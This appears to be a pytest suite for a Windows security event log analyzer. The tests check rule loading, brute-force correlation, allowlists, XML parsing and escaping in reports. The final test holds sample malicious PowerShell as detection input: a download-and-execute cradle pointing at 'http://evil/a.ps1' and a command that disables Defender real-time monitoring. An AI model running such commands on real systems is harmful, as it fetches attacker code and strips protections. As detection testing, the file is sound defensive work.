import json
import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from analyzer import Finding, RuleLoadError, SecurityEventAnalyzer
from loaders import LogLoadError, _xml_to_event, load_json_events
from reporters import to_html, to_json, to_markdown


@pytest.fixture
def rules_file(tmp_path):
    content = """
rules:
  - name: "Failed Logon"
    event_id: 4625
    severity: MEDIUM
    description: "Failed logon"
  - name: "Network Logon"
    event_id: 4624
    severity: HIGH
    description: "Network logon"
    match_fields:
      EventData.LogonType: "3"
    exclude_fields:
      EventData.TargetUserName: ["*$", "ANONYMOUS LOGON"]
"""
    p = tmp_path / "rules.yaml"
    p.write_text(content, encoding="utf-8")
    return p


def test_loads_valid_rules(rules_file):
    analyzer = SecurityEventAnalyzer(rules_file)
    assert len(analyzer.rules) == 2


def test_missing_rule_file_raises(tmp_path):
    with pytest.raises(RuleLoadError):
        SecurityEventAnalyzer(tmp_path / "nope.yaml")


def test_invalid_severity_rejected(tmp_path):
    p = tmp_path / "bad.yaml"
    p.write_text("rules:\n  - name: x\n    event_id: 1\n    severity: NOPE\n    description: d\n")
    with pytest.raises(RuleLoadError):
        SecurityEventAnalyzer(p)


def test_non_dict_rule_and_null_severity_rejected(tmp_path):
    p1 = tmp_path / "bad_item.yaml"
    p1.write_text("rules:\n  - just-a-string\n")
    with pytest.raises(RuleLoadError):
        SecurityEventAnalyzer(p1)

    p2 = tmp_path / "null_sev.yaml"
    p2.write_text("rules:\n  - name: x\n    event_id: 1\n    severity:\n    description: d\n")
    with pytest.raises(RuleLoadError):
        SecurityEventAnalyzer(p2)


def test_missing_required_key_rejected(tmp_path):
    p = tmp_path / "bad.yaml"
    p.write_text("rules:\n  - name: x\n    event_id: 1\n")
    with pytest.raises(RuleLoadError):
        SecurityEventAnalyzer(p)


def test_simple_event_id_match(rules_file):
    analyzer = SecurityEventAnalyzer(rules_file)
    findings = analyzer.analyze_event({"EventID": 4625})
    assert len(findings) == 1
    assert findings[0].rule_name == "Failed Logon"


def test_type_tolerant_event_id_and_field_match(rules_file):
    analyzer = SecurityEventAnalyzer(rules_file)
    findings = analyzer.analyze_event(
        {"EventID": "4624", "EventData": {"LogonType": 3, "TargetUserName": "alice"}}
    )
    assert len(findings) == 1
    assert findings[0].event_id == 4624


def test_exclude_fields_suppresses_windows_machine_account_noise(rules_file):
    analyzer = SecurityEventAnalyzer(rules_file)
    noisy = analyzer.analyze_event(
        {"EventID": 4624, "EventData": {"LogonType": "3", "TargetUserName": "WORKSTATION01$"}}
    )
    assert noisy == []


def test_allowlist_suppresses_known_good_users_and_ips(rules_file, tmp_path):
    allow = tmp_path / "allowlist.yaml"
    allow.write_text("users:\n  - svc_scanner*\nips:\n  - 10.99.0.1\n", encoding="utf-8")
    analyzer = SecurityEventAnalyzer(rules_file, allowlist_path=allow)
    events = [
        {"EventID": 4625, "EventData": {"TargetUserName": "svc_scanner01", "IpAddress": "1.2.3.4"}},
        {"EventID": 4625, "EventData": {"TargetUserName": "admin", "IpAddress": "10.99.0.1"}},
        {"EventID": 4625, "EventData": {"TargetUserName": "admin", "IpAddress": "10.10.14.22"}},
    ]
    findings = analyzer.analyze_all(events)
    assert len(findings) == 1
    assert analyzer.suppressed_count == 2


def test_threshold_correlation_detects_brute_force_burst(tmp_path):
    p = tmp_path / "thresh.yaml"
    p.write_text(
        """
rules:
  - name: "Brute Force Burst"
    event_id: 4625
    severity: HIGH
    description: "Repeated failed logons"
    threshold:
      count: 3
      window_seconds: 60
      group_by: "EventData.IpAddress"
""",
        encoding="utf-8",
    )
    analyzer = SecurityEventAnalyzer(p)
    # 2 failures -> should NOT fire
    two_events = [
        {"EventID": 4625, "TimeCreated": "2026-07-28T09:00:01Z", "EventData": {"IpAddress": "10.0.0.9"}},
        {"EventID": 4625, "TimeCreated": "2026-07-28T09:00:10Z", "EventData": {"IpAddress": "10.0.0.9"}},
    ]
    assert analyzer.analyze_all(two_events) == []

    # 3rd failure within 60s -> fires once
    three_events = two_events + [
        {"EventID": 4625, "TimeCreated": "2026-07-28T09:00:25Z", "EventData": {"IpAddress": "10.0.0.9"}},
    ]
    findings = analyzer.analyze_all(three_events)
    assert len(findings) == 1
    assert findings[0].rule_name == "Brute Force Burst"
    assert findings[0].event_data["matched_count"] == 3


def test_multi_event_id_and_wildcard_privileged_group(tmp_path):
    p = tmp_path / "groups.yaml"
    p.write_text(
        """
rules:
  - name: "Priv Group"
    event_id: [4728, 4732]
    severity: CRITICAL
    description: "Privileged group change"
    match_fields:
      EventData.GroupName: ["*Admins*", "Administrators"]
""",
        encoding="utf-8",
    )
    analyzer = SecurityEventAnalyzer(p)
    assert len(analyzer.analyze_event({"EventID": 4732, "EventData": {"GroupName": "Administrators"}})) == 1
    assert analyzer.analyze_event({"EventID": 4728, "EventData": {"GroupName": "Marketing Users"}}) == []


def test_no_match_returns_empty(rules_file):
    analyzer = SecurityEventAnalyzer(rules_file)
    assert analyzer.analyze_event({"EventID": 9999}) == []


def test_nested_field_match_required(rules_file):
    analyzer = SecurityEventAnalyzer(rules_file)
    non_matching = analyzer.analyze_event({"EventID": 4624, "EventData": {"LogonType": "2"}})
    matching = analyzer.analyze_event({"EventID": 4624, "EventData": {"LogonType": "3"}})
    assert non_matching == []
    assert len(matching) == 1
    assert matching[0].rule_name == "Network Logon"


def test_analyze_all_sorts_chronologically_with_undated_last(rules_file):
    analyzer = SecurityEventAnalyzer(rules_file)
    events = [
        {"EventID": 4625},
        {"EventID": 4625, "TimeCreated": "2026-01-02T00:00:00Z"},
        {"EventID": 4625, "TimeCreated": "2026-01-01T00:00:00Z"},
    ]
    findings = analyzer.analyze_all(events)
    assert [f.timestamp for f in findings] == [
        "2026-01-01T00:00:00Z",
        "2026-01-02T00:00:00Z",
        None,
    ]


def test_load_json_events_list(tmp_path):
    p = tmp_path / "logs.json"
    p.write_text('[{"EventID": 4625}, {"EventID": 4624}]')
    assert len(load_json_events(p)) == 2


def test_load_json_events_single_object(tmp_path):
    p = tmp_path / "logs.json"
    p.write_text('{"EventID": 4625}')
    assert len(load_json_events(p)) == 1


def test_load_ndjson_events(tmp_path):
    p = tmp_path / "logs.jsonl"
    p.write_text('{"EventID": 4625}\n{"EventID": 4624}\n')
    assert len(load_json_events(p)) == 2


def test_load_malformed_json_raises(tmp_path):
    p = tmp_path / "logs.json"
    p.write_text("{not valid json")
    with pytest.raises(LogLoadError):
        load_json_events(p)


def test_xml_to_event_extracts_userdata_for_eid_1102():
    xml = """
    <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
      <System>
        <Provider Name="Microsoft-Windows-Eventlog" />
        <EventID>1102</EventID>
        <TimeCreated SystemTime="2026-07-28T09:30:44Z" />
        <Channel>Security</Channel>
        <Computer>DC01.corp.local</Computer>
      </System>
      <UserData>
        <LogFileCleared xmlns="http://manifests.microsoft.com/win/2004/08/windows/eventlog">
          <SubjectUserName>svc_update</SubjectUserName>
        </LogFileCleared>
      </UserData>
    </Event>
    """
    event = _xml_to_event(xml)
    assert event["EventID"] == 1102
    assert event["Computer"] == "DC01.corp.local"
    assert event["Channel"] == "Security"
    assert event["EventData"]["SubjectUserName"] == "svc_update"


def test_reporters_json_html_escape_and_sort_order():
    findings = [
        Finding("Undated", "LOW", "pipe | break", 4624, None, ["T1078"]),
        Finding(
            "<script>alert(1)</script>",
            "HIGH",
            "desc",
            4625,
            "2026-01-01T00:00:00Z",
            ["T1110"],
        ),
    ]
    assert len(json.loads(to_json(findings))) == 2
    assert len(json.loads(to_json(findings, 10))) == 2

    html_out = to_html(findings, 10)
    assert "<script>alert(1)</script>" not in html_out
    assert "&lt;script&gt;alert(1)&lt;/script&gt;" in html_out
    assert html_out.index("2026-01-01T00:00:00Z") < html_out.index("Undated")

    md_out = to_markdown(findings, 10)
    assert "pipe \\| break" in md_out
    assert md_out.index("2026-01-01T00:00:00Z") < md_out.index("Undated")


def test_channel_guard_blocks_cross_channel_false_positives(tmp_path):
    p = tmp_path / "chan.yaml"
    p.write_text(
        """
rules:
  - name: "Failed Logon"
    channel: "Security"
    event_id: 4625
    severity: LOW
    description: "Security failed logon"
""",
        encoding="utf-8",
    )
    analyzer = SecurityEventAnalyzer(p)
    # Application log EID 4625 must NOT fire a Security rule
    assert analyzer.analyze_event({"EventID": 4625, "Channel": "Application"}) == []
    # Security log EID 4625 MUST fire
    assert len(analyzer.analyze_event({"EventID": 4625, "Channel": "Security"})) == 1
    # Minimal offline JSON without Channel still works
    assert len(analyzer.analyze_event({"EventID": 4625})) == 1


def test_defender_and_powershell_rules_with_zero_fp():
    rules_path = Path(__file__).resolve().parents[1] / "rules" / "rules.yaml"
    analyzer = SecurityEventAnalyzer(rules_path)

    # Windows Defender 1116, 1117, 5001
    defender_events = [
        {"EventID": 1116, "Channel": "Microsoft-Windows-Windows Defender/Operational", "EventData": {"ThreatName": "Trojan:Win32/Test"}},
        {"EventID": 1117, "Channel": "Microsoft-Windows-Windows Defender/Operational", "EventData": {"ThreatName": "Trojan:Win32/Test"}},
        {"EventID": 5001, "Channel": "Microsoft-Windows-Windows Defender/Operational", "EventData": {}},
        # Wrong channel must NOT trigger Defender rule
        {"EventID": 1116, "Channel": "Application", "EventData": {}},
    ]
    def_findings = analyzer.analyze_all(defender_events)
    assert len(def_findings) == 3
    assert {f.event_id for f in def_findings} == {1116, 1117, 5001}

    # PowerShell 4104: benign script block triggers 0 alerts; malicious triggers alert
    ps_events = [
        {"EventID": 4104, "Channel": "Microsoft-Windows-PowerShell/Operational", "EventData": {"ScriptBlockText": "Get-Date; Write-Host 'hello'"}},
        {"EventID": 4104, "Channel": "Microsoft-Windows-PowerShell/Operational", "EventData": {"ScriptBlockText": "IEX (New-Object Net.WebClient).DownloadString('http://evil/a.ps1')"}},
        {"EventID": 4104, "Channel": "Microsoft-Windows-PowerShell/Operational", "EventData": {"ScriptBlockText": "Set-MpPreference -DisableRealtimeMonitoring $true"}},
    ]
    ps_findings = analyzer.analyze_all(ps_events)
    assert len(ps_findings) == 2
    assert {f.severity for f in ps_findings} == {"HIGH", "CRITICAL"}
